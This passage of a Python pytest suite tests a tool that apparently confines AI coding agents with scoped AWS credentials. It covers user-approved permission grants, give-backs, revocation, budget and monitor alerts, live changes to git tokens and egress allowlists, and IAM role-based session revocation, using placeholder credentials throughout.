            assert answer["status"] == "approved" and answer["commit"] == commit
            assert self.run(workspace, "rev-parse", "agent/fix") == commit
            assert (workspace / "app.py").read_text() == "v1\n"
        finally:
            session.stop()
        assert not folder.exists()
        assert load_metadata(session.session_dir).git["clone"]["source"] == str(workspace.resolve())

    def test_unpushed_work_is_kept_under_refs_cactus(self, monkeypatch, quiet_host, layout, workspace):
        session = self.start(monkeypatch, layout, workspace)
        folder = Path(session.folder)
        self.run(folder, "checkout", "-q", "-b", "agent/wip")
        (folder / "app.py").write_text("wip\n")
        self.run(folder, "commit", "-qam", "wip")
        session.stop()
        assert self.run(workspace, "for-each-ref", "--format=%(refname)", "refs/cactus") == \
            f"refs/cactus/{session.session_id}/agent/wip"
        assert self.run(workspace, "branch", "--list", "agent/*") == ""

    def test_a_dead_sessions_copy_is_saved_and_removed_by_cactus_stop(self, monkeypatch, quiet_host, layout,
                                                                       workspace):
        from cactus.session import stop_workspace

        session = self.start(monkeypatch, layout, workspace)
        folder = Path(session.folder)
        self.run(folder, "checkout", "-q", "-b", "agent/crash")
        (folder / "app.py").write_text("crash\n")
        self.run(folder, "commit", "-qam", "crash")
        layout.active_file(session.ws_hash).unlink()  # the process died
        stop_workspace(str(workspace), layout)
        assert not folder.exists()
        assert f"refs/cactus/{session.session_id}/agent/crash" in self.run(workspace, "for-each-ref")


class TestRemovingPermissions:
    """Granted permissions taken back from the UI: new credentials, the container untouched, copies said."""

    def start(self, monkeypatch, layout, workspace, issues):
        sts, stubber = stubbed_sts(issues=issues)
        use_sts(monkeypatch, sts)
        session = make_session(perm_config(), workspace, layout)
        session.start()
        return session, stubber

    def test_remove_one_grant(self, monkeypatch, quiet_host, layout, workspace):
        session, stubber = self.start(monkeypatch, layout, workspace, issues=3)
        try:
            drop_request(session, "100", {**REQUEST, "profile": "default"})
            session.handle_requests(prompt_input=lambda _: "y")
            [grant] = session.grants
            assert grant.id == "100" and grant.scope == "session" and grant.reason == REQUEST["reason"]

            warnings = session.remove_grants(["100"])
            assert session.grants == []
            assert "Grant100" not in layers_text(session._states[0])
            assert json.loads((session.aws_dir / "default.json").read_text())["AccessKeyId"] == "ASIAEXAMPLE000002"
            stubber.assert_no_pending_responses()
            # STS cannot cancel the earlier credentials: the user is told until when a copy keeps the grant.
            [copies] = warnings
            assert "a copy of the earlier credentials keeps the permission until" in copies

            log = [json.loads(line) for line in layout.permission_log(session.session_id).read_text().splitlines()]
            assert log[-1]["id"] == "100" and log[-1]["status"] == "revoked" and log[-1]["copies_valid_until"]
            with pytest.raises(SessionError, match="no granted permission"):
                session.remove_grants(["nope"])
        finally:
            session.stop()

    def test_removing_a_saved_grant_removes_it_from_the_workspace(self, monkeypatch, quiet_host, layout, workspace):
        session, _ = self.start(monkeypatch, layout, workspace, issues=3)
        try:
            drop_request(session, "200", REQUEST)
            session.handle_requests(prompt_input=lambda _: "a")
            path = layout.workspace_policy_file(session.ws_hash, "default")
            assert path.exists() and session.grants[0].scope == "workspace"
            session.remove_grants()
            assert not path.exists() and session.grants == []
        finally:
            session.stop()

    def test_saved_grants_are_listed_at_start(self, monkeypatch, quiet_host, layout, workspace):
        from cactus.policies import save_grant

        save_grant(layout.workspace_policy_file(workspace_hash(str(workspace)), "default"),
                   [{"Sid": "Old", "Effect": "Allow", "Action": ["s3:GetObject"], "Resource": ["*"]}])
        session, _ = self.start(monkeypatch, layout, workspace, issues=1)
        try:
            [grant] = session.grants
            assert grant.id == "saved-default" and grant.scope == "workspace" and grant.statements[0]["Sid"] == "Old"
        finally:
            session.stop()

    def test_the_agent_gives_back_an_earlier_grant_with_its_next_request(self, monkeypatch, quiet_host, layout, workspace):
        """`remove` in a request: approved together with it, taken back like the user's own removal."""
        session, stubber = self.start(monkeypatch, layout, workspace, issues=4)
        try:
            drop_request(session, "100", REQUEST)
            session.handle_requests(prompt_input=lambda _: "y")
            assert "`100`" in (layout.context_dir(session.session_id) / CONTEXT_FILE).read_text()

            wider = {**REQUEST, "remove": ["100", "999"], "statements": [
                {"Effect": "Allow", "Action": "s3:GetObject", "Resource": "arn:aws:s3:::bucket/reports/*"}]}
            drop_request(session, "200", wider)
            session.handle_requests(prompt_input=lambda _: "y")
            answer = read_response(session, "200")
            assert answer["status"] == "approved" and answer["removed"] == ["100"]
            assert [g.id for g in session.grants] == ["200"]
            assert [s.get("Sid") for s in session._states[0].policy.grants] == ["Grant200"]
            log = [json.loads(line) for line in layout.permission_log(session.session_id).read_text().splitlines()]
            assert any("remove: no granted permission 999" in w for w in log[-1]["warnings"])
            assert any("keeps the permission until" in w for w in log[-1]["removal_warnings"])

            # Only giving back: applied at once, nobody asked, logged as such and listed for the Permissions page.
            drop_request(session, "300", {"reason": "done with the reports", "remove": ["200"]})
            session.handle_requests(prompt_input=lambda _: pytest.fail("a give-back is never asked"))
            assert read_response(session, "300")["status"] == "approved" and session.grants == []
            assert [(g["id"], g["request_id"]) for g in session.given_back] == [("200", "300")]
            log = [json.loads(line) for line in layout.permission_log(session.session_id).read_text().splitlines()]
            assert log[-1]["status"] == "given_back" and log[-1]["removed"] == ["200"]
            stubber.assert_no_pending_responses()
        finally:
            session.stop()

    def test_a_saved_grant_given_back_stays_saved(self, monkeypatch, quiet_host, layout, workspace):
        """The agent narrows its session; what later sessions get stays the user's to change."""
        session, _ = self.start(monkeypatch, layout, workspace, issues=3)
        try:
            drop_request(session, "400", REQUEST)
            session.handle_requests(prompt_input=lambda _: "a")
            drop_request(session, "401", {"reason": "no longer needed", "remove": ["400"]})
            session.handle_requests(prompt_input=lambda _: pytest.fail("asked"))
            answer = read_response(session, "401")
            assert answer["status"] == "approved" and "stays saved" in answer["message"]
            assert session.grants == [] and layout.workspace_policy_file(session.ws_hash, "default").exists()
        finally:
            session.stop()

    def test_giving_back_nothing_known_is_returned(self, monkeypatch, quiet_host, layout, workspace):
        session, _ = self.start(monkeypatch, layout, workspace, issues=1)
        try:
            drop_request(session, "402", {"reason": "tidy up", "remove": ["999"]})
            session.handle_requests(prompt_input=lambda _: pytest.fail("asked"))
            answer = read_response(session, "402")
            assert answer["status"] == "rejected" and "nothing to give back" in answer["message"]
        finally:
            session.stop()

    def test_a_request_too_large_asks_to_send_it_again_and_suggests_remove(self, monkeypatch, quiet_host, layout, workspace):
        session, _ = self.start(monkeypatch, layout, workspace, issues=1)
        try:
            big = {**REQUEST, "statements": [
                {"Effect": "Allow", "Action": [f"svc:Action{i:04d}" for i in range(200)], "Resource": "*"}]}
            drop_request(session, "500", big)
            session.handle_requests(prompt_input=answers())
            answer = read_response(session, "500")
            assert answer["status"] == "rejected" and '"remove"' in answer["message"] and "send it again" in answer["message"]
        finally:
            session.stop()

    @pytest.mark.parametrize("answer, revoked", [("y", True), ("", False)])
    def test_a_monitor_alert_offers_to_revoke_on_the_terminal(self, monkeypatch, quiet_host, layout, workspace,
                                                              capsys, answer, revoked):
        from cactus.notify import Notification

        session, _ = self.start(monkeypatch, layout, workspace, issues=1)
        session.assume_yes = False
        try:
            session._alerts.put(Notification(session_id=session.session_id, severity="high", kind="monitor",
                                             title="Anomaly in a running cactus session", reasons=["DeleteTable"]))
            assert session.handle_alerts(prompt_input=lambda _question: answer) == 1
            assert session.credentials_revoked is revoked
            assert "DeleteTable" in capsys.readouterr().out
            assert session.handle_alerts(prompt_input=lambda _question: pytest.fail("asked twice")) == 0
        finally:
            session.stop()

    @pytest.mark.parametrize("answer, revoked, stop", [("r", True, False), ("s", False, True), ("", False, False)])
    def test_a_budget_alert_offers_what_it_names(self, monkeypatch, quiet_host, layout, workspace, answer, revoked,
                                                 stop):
        from cactus.notify import Notification

        session, _ = self.start(monkeypatch, layout, workspace, issues=1)
        session.assume_yes = False
        asked = []
        try:
            session._alerts.put(Notification(session_id=session.session_id, severity="high", kind="budget",
                                             title="A cactus session went over its budget", reasons=["$5 of $1"],
                                             actions=["revoke", "stop"]))
            assert session.handle_alerts(prompt_input=lambda question: asked.append(question) or answer) == 1
            assert "[r] revoke" in asked[0] and "[s] stop" in asked[0]
            assert session.credentials_revoked is revoked
            assert layout.stop_request_file(session.session_id).exists() is stop
        finally:
            layout.stop_request_file(session.session_id).unlink(missing_ok=True)
            session.stop()

    def test_an_enforced_budget_alert_asks_nothing(self, monkeypatch, quiet_host, layout, workspace, capsys):
        from cactus.notify import Notification

        session, _ = self.start(monkeypatch, layout, workspace, issues=1)
        session.assume_yes = False
        try:
            session._alerts.put(Notification(session_id=session.session_id, severity="high", kind="budget",
                                             title="A cactus session went over its budget",
                                             reasons=["The session is being stopped (budget.enforce)."]))
            assert session.handle_alerts(prompt_input=lambda _q: pytest.fail("asked")) == 1
            assert "being stopped" in capsys.readouterr().out
        finally:
            session.stop()

    def test_revoke_credentials_keeps_the_container(self, monkeypatch, quiet_host, layout, workspace):
        session, _ = self.start(monkeypatch, layout, workspace, issues=1)
        tokens = layout.git_dir(session.session_id) / "credentials"
        tokens.write_text("github.com\tx\tghp\t*\n")  # as if git.credentials had named one
        try:
            warnings = session.revoke_credentials()
            assert len(warnings) == 2 and "keeps the permission until" in warnings[0]
            assert "git tokens removed" in warnings[1] and not tokens.exists()
            assert session.credentials_revoked and not (session.aws_dir / "default.json").exists()
            assert not any(c[0] == "docker" and "rm" in c for c in quiet_host.calls)
            drop_request(session, "300", REQUEST)
            session.handle_requests(prompt_input=answers())
            assert read_response(session, "300")["status"] == "rejected"
            with pytest.raises(SessionError, match="revoked"):
                session.remove_grants()
        finally:
            session.stop()

    def test_revoking_does_not_wait_for_an_open_question(self, monkeypatch, quiet_host, layout, workspace):
        """The budget's enforce or the phone revoke while the terminal asks; the approval then grants nothing."""
        import threading

        session, _ = self.start(monkeypatch, layout, workspace, issues=1)
        try:
            def revoke_then_approve(_prompt):
                revoking = threading.Thread(target=session.revoke_credentials)
                revoking.start()
                revoking.join(timeout=10)
                assert not revoking.is_alive(), "the revocation waited for the question"
                return "y"

            drop_request(session, "301", REQUEST)
            session.handle_requests(prompt_input=revoke_then_approve)
            assert session.credentials_revoked and not session.grants
            response = read_response(session, "301")
            assert response["status"] == "rejected" and "revoked" in response["message"]
            assert not (session.aws_dir / "default.json").exists()
        finally:
            session.stop()


IDENTITY = {"Account": "123456789012", "Arn": "arn:aws:sts::123456789012:assumed-role/AWSReservedSSO_Admin_abc/jane.doe",
            "UserId": "AROAEXAMPLE:jane.doe"}


class TestChangingWhileRunning:
    """Session.reconfigure: the AWS access of a running session, the container left as it is."""

    # A session policy that can delete: on readonly the destructive guard would change no layer (readonly
    # never deletes, so its denies are left out), and nothing would be issued again.
    BROAD = PoliciesConfig(default=PolicySpec(managed=["unrestricted"]))

    def start(self, monkeypatch, layout, workspace, broad=False, **config):
        sts, stubber = stubbed_sts(issues=1, layers=2 if broad else 1)
        use_sts(monkeypatch, sts)
        session = make_session(perm_config(**({"policies": self.BROAD} if broad else {}), **config), workspace, layout)
        session.start()
        return session, stubber

    def test_a_guard_raised_while_running(self, monkeypatch, quiet_host, layout, workspace):
        session, stubber = self.start(monkeypatch, layout, workspace, broad=True)
        try:
            stubber.add_response("get_caller_identity", IDENTITY)
            # `on` fills the guard layers' free room with its spare services: two guard layers, then the session's.
            add_scoped_issue(stubber, "ASIARECONF0000001", layers=3)
            warnings = session.reconfigure(perm_config(policies=self.BROAD, destructive_guard="on"),
                                           {"workspace": str(workspace), "settings": ["destructive_guard=on"]})
            stubber.assert_no_pending_responses()
            assert "DenyDestroyAll" in layers_text(session._states[0])
            assert json.loads((session.aws_dir / "default.json").read_text())["AccessKeyId"] == "ASIARECONF0000001"
            assert any("keeps the permission until" in w for w in warnings)
            assert session.config.destructive_guard == "on"
            meta = load_metadata(session.session_dir)
            assert meta.start_options["settings"] == ["destructive_guard=on"] and meta.profiles == ["default"]
            log = [json.loads(line) for line in layout.permission_log(session.session_id).read_text().splitlines()]
            assert log[-1]["status"] == "reconfigured" and log[-1]["profiles"] == ["default"]
            assert "deletion guard" in (layout.context_dir(session.session_id) / CONTEXT_FILE).read_text()
        finally:
            session.stop()

    def test_git_changes_while_running_and_the_agent_is_told(self, monkeypatch, quiet_host, layout, workspace, tmp_path):
        """A token added mid-session: the files git reads replaced in place, the AWS access untouched."""
        from cactus.config import GitConfig, GitCredential
        from cactus.gitaccess import CREDENTIALS_FILE as GIT_TOKENS, GITCONFIG_FILE

        session, stubber = self.start(monkeypatch, layout, workspace)
        told = []
        monkeypatch.setattr(session, "notify_agent", told.append)
        token = tmp_path / "bitbucket.token"
        token.write_text("ATBBexample\n")  # a placeholder  # pragma: allowlist secret
        token.chmod(0o600)
        git = GitConfig(credentials=[GitCredential(host="bitbucket.org", token_file=token, remotes=["acme/*"])])
        try:
            key_before = (session.aws_dir / "default.json").read_text()
            stubber.add_response("get_caller_identity", IDENTITY)
            warnings = session.reconfigure(perm_config(git=git), {"workspace": str(workspace),
                                                                  "git_tokens": [{"host": "bitbucket.org"}]})
            stubber.assert_no_pending_responses()
            git_dir = layout.git_dir(session.session_id)
            assert "bitbucket.org" in (git_dir / GIT_TOKENS).read_text()
            assert "cactus-git-credential" in (git_dir / GITCONFIG_FILE).read_text()
            assert session.changed_other and any("bitbucket.org" in w for w in warnings)
            assert (session.aws_dir / "default.json").read_text() == key_before  # the AWS access is the same
            assert told and "bitbucket.org" in told[-1]
            assert "bitbucket.org" in (layout.context_dir(session.session_id) / CONTEXT_FILE).read_text()

            # Taken away again: the token file goes with it.
            stubber.add_response("get_caller_identity", IDENTITY)
            session.reconfigure(perm_config(), {"workspace": str(workspace)})
            assert not (git_dir / GIT_TOKENS).exists()
        finally:
            session.stop()

    def test_token_hosts_follow_in_the_allowlist_and_approvals_stay(self, monkeypatch, quiet_host, layout, workspace,
                                                                    tmp_path):
        """
        With the allowlist, a token host added live is allowed, and taken out again when its token is (it was
        kept before, then counted as a session approval); hosts the user approved in the session stay. Taking a
        token away tells the user, not the agent, that a copy may outlive it.
        """
        from cactus.config import EgressConfig, GitConfig, GitCredential
        from cactus.egress import EgressSetup, session_policy

        session, stubber = self.start(monkeypatch, layout, workspace)
        told = []
        monkeypatch.setattr(session, "notify_agent", told.append)
        config_file = tmp_path / "egress.json"
        policy = session_policy(session.config)
        session.egress = EgressSetup(name="proxy", allow=list(policy["allow"]), log_file=tmp_path / "log",
                                     config_file=config_file, policy=dict(policy))
        session._egress_granted = ["approved.example.com"]  # a network request approved in this session
        token = tmp_path / "git.token"
        token.write_text("glpat-example\n")  # a placeholder  # pragma: allowlist secret
        token.chmod(0o600)
        git = GitConfig(credentials=[GitCredential(host="git.example.com", token_file=token, remotes=["*"])])
        try:
            stubber.add_response("get_caller_identity", IDENTITY)
            session.reconfigure(perm_config(git=git), {"workspace": str(workspace)})
            allow = json.loads(config_file.read_text())["allow"]
            assert "git.example.com" in allow and "approved.example.com" in allow

            stubber.add_response("get_caller_identity", IDENTITY)
            warnings = session.reconfigure(perm_config(), {"workspace": str(workspace)})
            allow = json.loads(config_file.read_text())["allow"]
            assert "git.example.com" not in allow and "approved.example.com" in allow
            assert any("Taken out of the session: the token for git.example.com" in w for w in warnings)
            assert "Taken out" not in told[-1]

            # An egress change later keeps the approval and does not bring the old token host back.
            stubber.add_response("get_caller_identity", IDENTITY)
            session.reconfigure(perm_config(egress=EgressConfig(allow=["docs.example.com"])),
                                {"workspace": str(workspace)})
            allow = json.loads(config_file.read_text())["allow"]
            assert "docs.example.com" in allow and "approved.example.com" in allow and "git.example.com" not in allow
        finally:
            session.egress = None
            session.stop()

    def test_a_host_login_switched_to_another_account_is_a_high_alert(self, monkeypatch, quiet_host, layout, workspace,
                                                                      capsys):
        """HostLoginWriter's alert (auth.host_login: share) is printed and published once, as high."""
        from cactus.agents import CLAUDE_CODE

        session, _ = self.start(monkeypatch, layout, workspace)
        try:
            session._host_login[CLAUDE_CODE.name].alerts.append("~/.claude/.credentials.json is now signed in to "
                                                                 "another account")
            session._sync_login()
            session._sync_login()
            notices = [n for n in read_notifications(layout.notifications) if n["kind"] == "login"]
            assert len(notices) == 1 and notices[0]["severity"] == "high"
            assert capsys.readouterr().out.count("WARNING: Claude Code login on this computer") == 1
        finally:
            session.stop()

    def test_a_git_token_that_cannot_be_read_changes_nothing(self, monkeypatch, quiet_host, layout, workspace, tmp_path):
        from cactus.config import GitConfig, GitCredential
        from cactus.gitaccess import GITCONFIG_FILE

        session, _ = self.start(monkeypatch, layout, workspace)
        before = (layout.git_dir(session.session_id) / GITCONFIG_FILE).read_text()
        git = GitConfig(credentials=[GitCredential(host="bitbucket.org", token_file=tmp_path / "absent", remotes=["*"])])
        try:
            with pytest.raises(SessionError, match="keeps what it had"):
                session.reconfigure(perm_config(git=git), {"workspace": str(workspace)})
            assert (layout.git_dir(session.session_id) / GITCONFIG_FILE).read_text() == before
            assert not session.config.git.credentials
        finally:
            session.stop()

    def test_git_and_egress_options_are_live(self):
        from cactus.session import options_needing_restart
        old = {"workspace": "/w", "git_identity": "host", "egress_allow": ["a.example.com"]}
        new = {"workspace": "/w", "git_identity": "none", "egress_allow": ["b.example.com"], "git_ssh_key_file": "/k",
               "settings": ["git.credentials+=[]", "egress.deny=[x.example.com]"]}
        assert options_needing_restart(old, new) == []
        assert options_needing_restart(old, {**new, "git_clone": True, "egress": "allowlist"}) == ["egress", "git_clone"]

    def test_nothing_new_issues_nothing(self, monkeypatch, quiet_host, layout, workspace):
        session, stubber = self.start(monkeypatch, layout, workspace)
        try:
            stubber.add_response("get_caller_identity", IDENTITY)
            assert session.reconfigure(perm_config(), {"workspace": str(workspace)}) == [
                "nothing changes for the session's AWS access"]
            stubber.assert_no_pending_responses()
        finally:
            session.stop()

    def test_a_profile_added_then_removed(self, monkeypatch, quiet_host, layout, workspace):
        session, stubber = self.start(monkeypatch, layout, workspace)
        try:
            stubber.add_response("get_caller_identity", IDENTITY)
            stubber.add_response("get_caller_identity", IDENTITY)
            add_scoped_issue(stubber, "ASIADEVPROFILE001")
            session.reconfigure(perm_config(profiles=["default", "dev"]), {"workspace": str(workspace)})
            assert [s.name for s in session._states] == ["default", "dev"]
            assert (session.aws_dir / "dev.json").exists() and "[profile dev]" in (session.aws_dir / "config").read_text()

            stubber.add_response("get_caller_identity", IDENTITY)
            warnings = session.reconfigure(perm_config(profiles=["default"]), {"workspace": str(workspace)})
            stubber.assert_no_pending_responses()
            assert [s.name for s in session._states] == ["default"] and not (session.aws_dir / "dev.json").exists()
            assert any("dev" in w for w in warnings)
            # The report still finds what the removed profile did: its record stays.
            assert load_metadata(session.session_dir).profiles == ["default", "dev"]
        finally:
            session.stop()

    def test_a_refusal_changes_nothing(self, monkeypatch, quiet_host, layout, workspace):
        session, stubber = self.start(monkeypatch, layout, workspace, broad=True)
        before = (session.aws_dir / "default.json").read_text()
        try:
            stubber.add_response("get_caller_identity", IDENTITY)
            stubber.add_client_error("get_scoped_credentials", "AccessDenied")
            with pytest.raises(SessionError, match="keeps its access"):
                session.reconfigure(perm_config(policies=self.BROAD, destructive_guard="on"),
                                    {"workspace": str(workspace)})
            assert session.config.destructive_guard == "off" and "DenyDestroy" not in layers_text(session._states[0])
            assert (session.aws_dir / "default.json").read_text() == before
            assert session.metadata.start_options is None  # as it started (make_session records none)
        finally:
            session.stop()

    def test_a_failure_reading_a_profile_leaves_the_record_as_it_was(self, monkeypatch, quiet_host, layout,
                                                                      workspace):
        """Not only a SessionError: STS failing (throttled, unreachable) changes nothing, and says so as one."""
        session, stubber = self.start(monkeypatch, layout, workspace)
        try:
            session.metadata.guard_raised = {"default": ["iam:PassRole"]}
            before = session.metadata.to_dict()
            stubber.add_client_error("get_caller_identity", "Throttling")
            with pytest.raises(SessionError, match="keeps its access"):
                session.reconfigure(perm_config(destructive_guard="on"),
                                    {"workspace": str(workspace), "settings": ["destructive_guard=on"]})
            assert session.metadata.to_dict() == before and session.config.destructive_guard == "off"
        finally:
            session.stop()

    def test_grants_keep_their_ids(self, monkeypatch, quiet_host, layout, workspace):
        """An `always` grant approved in this session keeps its request's id: a later give-back names it."""
        sts, stubber = stubbed_sts(issues=3, layers=2)
        use_sts(monkeypatch, sts)
        session = make_session(perm_config(policies=self.BROAD), workspace, layout)
        session.start()
        try:
            drop_request(session, "101", REQUEST)
            session.handle_requests(prompt_input=lambda _: "a")
            drop_request(session, "102", {**REQUEST, "statements": [
                {"Effect": "Allow", "Action": "s3:GetObject", "Resource": "arn:aws:s3:::bucket/reports/*"}]})
            session.handle_requests(prompt_input=lambda _: "y")
            assert [(g.id, g.scope) for g in session.grants] == [("101", "workspace"), ("102", "session")]

            stubber.add_response("get_caller_identity", IDENTITY)
            # `on` fills a second guard layer with its spare services.
            add_scoped_issue(stubber, "ASIARECONF0000001", layers=3)
            session.reconfigure(perm_config(policies=self.BROAD, destructive_guard="on"), {"workspace": str(workspace)})
            assert [(g.id, g.scope) for g in session.grants] == [("101", "workspace"), ("102", "session")]

            add_scoped_issue(stubber, "ASIAGIVEBACK00001", layers=3)
            drop_request(session, "103", {"reason": "done", "remove": ["101"]})
            session.handle_requests(prompt_input=lambda _: pytest.fail("asked"))
            assert read_response(session, "103")["status"] == "approved"
            assert [g.id for g in session.grants] == ["102"]
            stubber.assert_no_pending_responses()
        finally:
            session.stop()

    def test_no_aws_either_way_is_refused(self, monkeypatch, quiet_host, layout, workspace):
        session, _ = self.start(monkeypatch, layout, workspace)
        try:
            with pytest.raises(SessionError, match="cannot be added to or removed"):
                session.reconfigure(perm_config(profiles=[]), {"workspace": str(workspace)})
        finally:
            session.stop()


class TestOptionsNeedingRestart:
    def test_only_the_aws_access_changes_while_running(self):
        from cactus.session import options_needing_restart

        old = {"workspace": "/w", "launch_ide": True, "permissions": ["default=readonly"], "agent": "claude-code",
               "settings": ["resume.local=true", "destructive_guard=on"]}
        live = {**old, "permissions": ["default=PowerUserAccess", "dev"], "escalation_guard": "medium",
                "exfiltration_guard": "account", "settings": ["resume.local=true", "ceiling=readonly"]}
        assert options_needing_restart(old, live) == []
        fixed = {**old, "agent": "codex", "egress": "allowlist", "settings": ["mcp_only=true", "destructive_guard=on"]}
        assert options_needing_restart(old, fixed) == ["agent", "egress", "-s mcp_only", "-s resume.local"]


class TestSavedGrants:
    def test_listed_by_workspace_and_removed(self, layout, tmp_path):
        from cactus.policies import save_grant
        from cactus.session import remove_saved_grant, saved_grants

        workspace = tmp_path / "proj"
        workspace.mkdir()
        ws = workspace_hash(str(workspace))
        meta = SessionMetadata(session_id="cactus-0000000000000001", start_time="2026-11-24T10:00:00+00:00",
                               workspace_path=str(workspace))
        layout.ensure(ws, meta.session_id)
        save_metadata(meta, layout.session_dir(meta.session_id))
        first = {"Sid": "A", "Effect": "Allow", "Action": "s3:GetObject", "Resource": "*"}
        second = {"Sid": "B", "Effect": "Allow", "Action": "s3:PutObject", "Resource": "*"}
        save_grant(layout.workspace_policy_file(ws, "default"), [first, second])

        [entry] = saved_grants(layout)
        assert entry["workspace"] == str(workspace) and entry["profile"] == "default" and len(entry["statements"]) == 2
        assert saved_grants(layout, str(workspace)) == [entry] and saved_grants(layout, str(tmp_path)) == []
        remove_saved_grant(layout, ws, "default", first)
        assert saved_grants(layout)[0]["statements"] == [second]
        remove_saved_grant(layout, ws, "default")
        assert saved_grants(layout) == [] and not layout.workspace_policy_file(ws, "default").exists()
        with pytest.raises(SessionError):
            remove_saved_grant(layout, "../etc", "default")


class TestSavedGrantsPaths:
    def test_a_workspace_is_found_as_a_session_names_it(self, layout, tmp_path, monkeypatch):
        """`~` and a symbolic link reach the workspace a session hashed (its resolved path)."""
        from cactus.policies import save_grant
        from cactus.session import saved_grants

        workspace = tmp_path / "proj"
        workspace.mkdir()
        link = tmp_path / "link"
        link.symlink_to(workspace)
        save_grant(layout.workspace_policy_file(workspace_hash(str(workspace.resolve())), "default"),
                   [{"Sid": "A", "Effect": "Allow", "Action": "s3:GetObject", "Resource": "*"}])
        monkeypatch.setenv("HOME", str(tmp_path))
        for spelled in (str(link), "~/proj", "~/link"):
            [entry] = saved_grants(layout, spelled)
            assert entry["profile"] == "default" and entry["workspace"] == str(workspace.resolve()), spelled


class FakeIam:
    """IAM's inline role policies, kept in a dict: what revoke.py reads and writes on the cactus role."""

    def __init__(self):
        self.policies: dict[tuple[str, str], str] = {}
        self.writes = 0

    def _missing(self, op):
        from botocore.exceptions import ClientError
        return ClientError({"Error": {"Code": "NoSuchEntity", "Message": "no such policy"}}, op)

    def get_role_policy(self, RoleName, PolicyName):
        if (RoleName, PolicyName) not in self.policies:
            raise self._missing("GetRolePolicy")
        return {"PolicyDocument": json.loads(self.policies[(RoleName, PolicyName)])}

    def put_role_policy(self, RoleName, PolicyName, PolicyDocument):
        self.writes += 1
        self.policies[(RoleName, PolicyName)] = PolicyDocument

    def delete_role_policy(self, RoleName, PolicyName):
        self.policies.pop((RoleName, PolicyName), None)


def role_response(access_key_id="ASIAROLE00000000", source_identity="jane.doe", minutes=30):
    return {"Credentials": {"AccessKeyId": access_key_id, "SecretAccessKey": "s" * 40,  # fake  # pragma: allowlist secret
                            "SessionToken": "t" * 40,
                            "Expiration": datetime.now(timezone.utc) + timedelta(minutes=minutes)},
            "AssumedRoleUser": {"AssumedRoleId": "AROAROLE:session-1",
                                "Arn": "arn:aws:sts::123456789012:assumed-role/CactusAgentRole/session-1"},
            "PackedPolicySize": 12, **({"SourceIdentity": source_identity} if source_identity else {})}


class TestCactusRole:
    """The optional cactus role (role_name, roles): AssumeRole instead of scoping, revoked in IAM."""

    def start(self, monkeypatch, layout, workspace, responses, config=None, iam=None):
        sts = boto3.client("sts", region_name="us-east-1")
        stubber = Stubber(sts)
        stubber.add_response("get_caller_identity", {
            "Account": "123456789012", "UserId": "AROAEXAMPLE:jane.doe",
            "Arn": "arn:aws:sts::123456789012:assumed-role/AWSReservedSSO_Admin_abc/jane.doe"})
        for response in responses:
            if isinstance(response, tuple):
                stubber.add_client_error("assume_role", *response)
            else:
                stubber.add_response("assume_role", response)
        stubber.activate()
        iam = iam or FakeIam()
        use_aws(monkeypatch, lambda p: {"sts": sts, "iam": iam})
        session = make_session(config or perm_config(role_name="CactusAgentRole"), workspace, layout)
        session.start()
        return session, stubber, iam

    def test_the_role_is_assumed_with_the_session_policy(self, monkeypatch, quiet_host, layout, workspace):
        session, stubber, _ = self.start(monkeypatch, layout, workspace, [role_response()])
        try:
            state = session._states[0]
            assert state.role.role_arn == "arn:aws:iam::123456789012:role/CactusAgentRole"
            assert state.role.session_name == "session-" + session.session_id.removeprefix("cactus-")
            assert state.role.source_identity == "jane.doe"
            # readonly is AWS's ReadOnlyAccess there, by ARN; the inline part holds the denies alone.
            assert state.role.policy_arns == ["arn:aws:iam::aws:policy/ReadOnlyAccess"]
            assert "DenyNewCredentials" in state.role.inline_policy and "s3:Get*" not in state.role.inline_policy
            assert json.loads((session.aws_dir / "default.json").read_text())["AccessKeyId"] == "ASIAROLE00000000"
            meta = load_metadata(session.session_dir)
            assert meta.roles == {"default": state.role.role_arn} and meta.source_identities == {"default": "jane.doe"}
            assert meta.role_session_name == state.role.session_name and meta.session_policies["default"]["role"]
            stubber.assert_no_pending_responses()
        finally:
            session.stop()

    def test_guards_too_large_for_the_inline_policy_are_scoped_onto_the_role_s_session(self, monkeypatch, quiet_host,
                                                                                         layout, workspace, capsys):
        """The role's inline policy holds 2,048 characters: the rest of the guards go as scoped layers on it."""
        sts = boto3.client("sts", region_name="us-east-1")
        stubber = Stubber(sts)
        stubber.add_response("get_caller_identity", {
            "Account": "123456789012", "UserId": "AROAEXAMPLE:jane.doe",
            "Arn": "arn:aws:sts::123456789012:assumed-role/AWSReservedSSO_Admin_abc/jane.doe"})
        stubber.add_response("assume_role", role_response())
        for i in range(3):
            stubber.add_response("get_scoped_credentials", scoped_response(f"ASIASCOPEDROLE0{i}"))
        stubber.activate()
        use_aws(monkeypatch, lambda p: {"sts": sts, "iam": FakeIam()})
        config = perm_config(role_name="CactusAgentRole", destructive_guard="own",
                             egress=EgressConfig(exfiltration_guard="org"))
        session = make_session(config, workspace, layout)
        session.start()
        try:
            state = session._states[0]
            layers = state.policy.layers()
            assert 1 <= len(layers) <= 3 and "DenyDestroyOwn" in "".join(layers)
            assert "DenyRescope" in layers[-1]
            # The inline policy keeps only what lets the host add those layers.
            assert "DenyDestroyOwn" not in state.role.inline_policy
            assert "sts:GetScopedCredentials" in state.role.inline_policy
            assert state.credentials.access_key_id == f"ASIASCOPEDROLE0{len(layers) - 1}"
            assert load_metadata(session.session_dir).source_identities == {"default": "jane.doe"}
            assert "scoped layers on the role's session" in capsys.readouterr().out
        finally:
            session.stop()

    def test_a_refused_source_identity_is_dropped_once(self, monkeypatch, quiet_host, layout, workspace, capsys):
        refused = ("AccessDenied", "User: x is not authorized to perform: sts:SetSourceIdentity on resource: y")
        session, stubber, _ = self.start(monkeypatch, layout, workspace,
                                         [refused, role_response(source_identity=None), role_response("ASIAROLE00000001", None)])
        try:
            state = session._states[0]
            assert state.source_identity_refused and state.role.source_identity is None
            assert "sts:SetSourceIdentity was refused" in capsys.readouterr().out
            state.credentials.expiration = datetime.now(timezone.utc)
            session._renew_credentials()  # renewed without asking for it again
            assert json.loads((session.aws_dir / "default.json").read_text())["AccessKeyId"] == "ASIAROLE00000001"
            stubber.assert_no_pending_responses()
        finally:
            session.stop()

    def test_revoking_denies_the_issued_credentials_in_iam(self, monkeypatch, quiet_host, layout, workspace):
        session, _, iam = self.start(monkeypatch, layout, workspace, [role_response()])
        try:
            warnings = session.revoke_credentials()
            assert warnings == [] and session.credentials_revoked
            document = json.loads(iam.policies[("CactusAgentRole", "RevokedSessions")])
            [statement] = document["Statement"]
            assert statement["Condition"]["StringLike"]["aws:userid"] == f"*:{session._states[0].role.session_name}"
